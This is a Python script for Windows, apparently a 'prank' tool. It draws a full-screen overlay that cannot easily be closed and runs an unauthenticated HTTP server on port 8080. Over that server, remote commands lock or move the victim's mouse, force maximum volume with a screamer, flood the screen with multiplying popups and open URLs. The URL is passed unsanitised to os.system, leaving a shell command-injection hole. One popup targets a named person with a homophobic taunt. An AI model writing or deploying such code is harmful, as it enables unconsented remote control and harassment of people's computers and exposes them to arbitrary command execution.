import tkinter as tk
import random
from http.server import BaseHTTPRequestHandler, HTTPServer
import threading
import urllib.parse
import sys
import winsound
import os
import ctypes

active_root = None
monkeys = []
canvas_ref = None
mouse_locked = False
screamer_active = False

MONKEY_SIZE = 90

class RemoteMonkey:
    def __init__(self, canvas, sw, sh):
        self.canvas = canvas
        self.sw = sw
        self.sh = sh
        self.x = random.randint(100, sw - 150)
        self.y = random.randint(100, sh - 150)
        self.dx = random.choice([-1, 1]) * random.randint(8, 16)
        self.dy = random.choice([-1, 1]) * random.randint(8, 16)
        
        body_color = random.choice(['#8B4513', '#A0522D', '#CD853F'])
        face_color = '#FFB6C1'
        
        self.ear1 = canvas.create_oval(0, 0, 25, 25, fill=body_color, outline="")
        self.ear2 = canvas.create_oval(0, 0, 25, 25, fill=body_color, outline="")
        self.head = canvas.create_oval(0, 0, MONKEY_SIZE, MONKEY_SIZE, fill=body_color, outline="")
        self.face = canvas.create_oval(0, 0, MONKEY_SIZE-25, MONKEY_SIZE-35, fill=face_color, outline="")
        self.eye1 = canvas.create_oval(0, 0, 10, 10, fill="black", outline="")
        self.eye2 = canvas.create_oval(0, 0, 10, 10, fill="black", outline="")
        self.mouth = canvas.create_arc(0, 0, 35, 15, start=0, extent=-180, fill="#FF69B4", outline="black")
        self.update_position()

    def update_position(self):
        self.canvas.coords(self.head, self.x, self.y, self.x + MONKEY_SIZE, self.y + MONKEY_SIZE)
        self.canvas.coords(self.ear1, self.x - 8, self.y + 12, self.x + 17, self.y + 37)
        self.canvas.coords(self.ear2, self.x + MONKEY_SIZE - 17, self.y + 12, self.x + MONKEY_SIZE + 8, self.y + 37)
        self.canvas.coords(self.face, self.x + 12, self.y + 30, self.x + MONKEY_SIZE - 12, self.y + MONKEY_SIZE - 5)
        self.canvas.coords(self.eye1, self.x + 25, self.y + 40, self.x + 35, self.y + 50)
        self.canvas.coords(self.eye2, self.x + MONKEY_SIZE - 35, self.y + 40, self.x + MONKEY_SIZE - 25, self.y + 50)
        self.canvas.coords(self.mouth, self.x + MONKEY_SIZE//2 - 17, self.y + 60, self.x + MONKEY_SIZE//2 + 17, self.y + 75)

    def move(self):
        self.x += self.dx
        self.y += self.dy
        if self.x <= 5 or self.x + MONKEY_SIZE >= self.sw - 5: self.dx *= -1
        if self.y <= 5 or self.y + MONKEY_SIZE >= self.sh - 5: self.dy *= -1
        self.update_position()

def trigger_audio():
    for _ in range(5):
        winsound.Beep(2800, 250)
        winsound.Beep(1300, 150)

def set_max_volume():
    # Отправляет системные нажатия клавиши "Увеличить громкость" до максимума
    try:
        WM_APPCOMMAND = 0x0319
        APPCOMMAND_VOLUME_UP = 0xA
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        for _ in range(50): # 50 шагов гарантированно выкрутят звук на 100%
            ctypes.windll.user32.SendMessageW(hwnd, WM_APPCOMMAND, 0, APPCOMMAND_VOLUME_UP << 16)
    except:
        pass

def show_remote_text(msg):
    global active_root, canvas_ref
    if active_root and canvas_ref:
        sw = active_root.winfo_screenwidth()
        sh = active_root.winfo_screenheight()
        canvas_ref.create_text(sw // 2, sh // 2, text=msg, font=("Impact", 85, "bold"), fill="#00FFFF", tags="remote_msg")

def create_troll_popup():
    # Создание вложенного окна-ловушки с размножением
    popup = tk.Toplevel(active_root)
    popup.title("Test")
    popup.configure(bg='#121212')
    popup.overrideredirect(True)
    popup.attributes("-topmost", True)
    w, h = 500, 250
    sw, sh = popup.winfo_screenwidth(), popup.winfo_screenheight()
    popup.geometry(f"{w}x{h}+{random.randint(100, sw-600)}+{random.randint(100, sh-400)}")

    label = tk.Label(popup, text="Oskar, naciśnij przycisk,\njeśli jesteś gejem", font=("Arial", 20, "bold"), fg="#ffffff", bg="#121212")
    label.pack(pady=20)
    
    b1 = tk.Button(popup, text="Tak", font=("Arial", 14, "bold"), bg="#00ff00")
    b1.place(x=90, y=140, width=120, height=45)
    b2 = tk.Button(popup, text="Nie", font=("Arial", 14, "bold"), bg="#ff0000", fg="white")
    b2.place(x=290, y=140, width=120, height=45)

    def spawn_more(e):
        create_troll_popup()
        create_troll_popup()

    b1.bind("<Enter>", spawn_more)
    b2.bind("<Enter>", spawn_more)

def force_screamer():
    global active_root, canvas_ref
    if active_root and canvas_ref:
        sw = active_root.winfo_screenwidth()
        sh = active_root.winfo_screenheight()
        active_root.config(bg='black')
        canvas_ref.config(bg='black')
        active_root.wm_attributes("-transparentcolor", "#010101")
        draw_scary_face(canvas_ref, sw, sh)

def force_normal():
    global active_root, canvas_ref
    if active_root and canvas_ref:
        canvas_ref.delete("all")
        active_root.config(bg='#00FF00')
        canvas_ref.config(bg='#00FF00')
        active_root.wm_attributes("-transparentcolor", '#00FF00')

class PrankServer(BaseHTTPRequestHandler):
    def do_GET(self):
        global active_root, monkeys, canvas_ref, mouse_locked, screamer_active
        
        parsed_url = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed_url.query)
        
        if 'cmd' in query:
            cmd = query['cmd'][0]
            
            if cmd == 'spawn_monkeys' and canvas_ref and active_root:
                sw = active_root.winfo_screenwidth()
                sh = active_root.winfo_screenheight()
                for _ in range(10): monkeys.append(RemoteMonkey(canvas_ref, sw, sh))
            elif cmd == 'lock_mouse':
                mouse_locked = True
            elif cmd == 'unlock_mouse':
                mouse_locked = False
            elif cmd == 'move_mouse' and active_root:
                try:
                    rx = float(query['x'][0])
                    ry = float(query['y'][0])
                    sw = active_root.winfo_screenwidth()
                    sh = active_root.winfo_screenheight()
                    active_root.warp_pointer(int(rx * sw), int(ry * sh))
                except: pass
            elif cmd == 'start_screamer':
                screamer_active = True
                set_max_volume()
                if active_root: active_root.after_idle(force_screamer)
                threading.Thread(target=trigger_audio, daemon=True).start()
            elif cmd == 'stop_screamer':
                screamer_active = False
                if active_root: active_root.after_idle(force_normal)
            elif cmd == 'send_text' and 'text' in query:
                msg = query['text'][0]
                if active_root: active_root.after_idle(lambda: show_remote_text(msg))
            elif cmd == 'open_site' and 'url' in query:
                site = query['url'][0]
                os.system(f'start "" "{site}"')
            elif cmd == 'troll_window' and active_root:
                active_root.after_idle(create_troll_popup)
            elif cmd == 'clear' and canvas_ref:
                monkeys.clear()
                screamer_active = False
                if active_root: active_root.after_idle(force_normal)
            elif cmd == 'kill' and active_root:
                active_root.destroy()
                sys.exit(0)

        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-type", "text/plain")
        self.end_headers()
        self.wfile.write(b"OK")

def start_server():
    server = HTTPServer(('0.0.0.0', 8080), PrankServer)
    server.serve_forever()

def draw_scary_face(canvas, sw, sh):
    canvas.delete("all")
    canvas.create_oval(sw//2 - 250, sh//2 - 200, sw//2 - 50, sh//2, fill="white", outline="red", width=5)
    canvas.create_oval(sw//2 + 50, sh//2 - 200, sw//2 + 250, sh//2, fill="white", outline="red", width=5)
    canvas.create_oval(sw//2 - 170, sh//2 - 120, sw//2 - 130, sh//2 - 80, fill="red")
    canvas.create_oval(sw//2 + 130, sh//2 - 120, sw//2 + 170, sh//2 - 80, fill="red")
    canvas.create_oval(sw//2 - 300, sh//2 + 50, sw//2 + 300, sh//2 + 250, fill="black", outline="red", width=4)
    for i in range(-250, 260, 40):
        canvas.create_polygon(sw//2 + i, sh//2 + 75, sw//2 + i + 20, sh//2 + 130, sw//2 + i + 40, sh//2 + 75, fill="white")
        canvas.create_polygon(sw//2 + i, sh//2 + 225, sw//2 + i + 20, sw//2 + 170, sw//2 + i + 40, sw//2 + 225, fill="white")

def run_troll_screen():
    global active_root, canvas_ref, mouse_locked, screamer_active
    root = tk.Tk()
    active_root = root
    sw, sh = root.winfo_screenwidth(), root.winfo_screenheight()
    root.geometry(f"{sw}x{sh}+0+0")
    root.overrideredirect(True)
    root.attributes("-topmost", True)
    
    trans_color = '#00FF00' 
    root.config(bg=trans_color)
    root.wm_attributes("-transparentcolor", trans_color)

    canvas_ref = tk.Canvas(root, width=sw, height=sh, bg=trans_color, highlightthickness=0)
    canvas_ref.pack()

    root.protocol("WM_DELETE_WINDOW", lambda: None)
    root.bind("<Alt-F4>", lambda e: "break")
    root.bind("<Control-Shift-Escape>", lambda e: "break")
    root.bind("<Control-Escape>", lambda e: root.destroy())

    def animation_loop():
        if not screamer_active:
            for m in monkeys: m.move()
            if mouse_locked: root.warp_pointer(sw // 2, sh // 2)
        root.after(16, animation_loop)

    animation_loop()
    root.mainloop()

if __name__ == "__main__":
    threading.Thread(target=start_server, daemon=True).start()
    run_troll_screen()
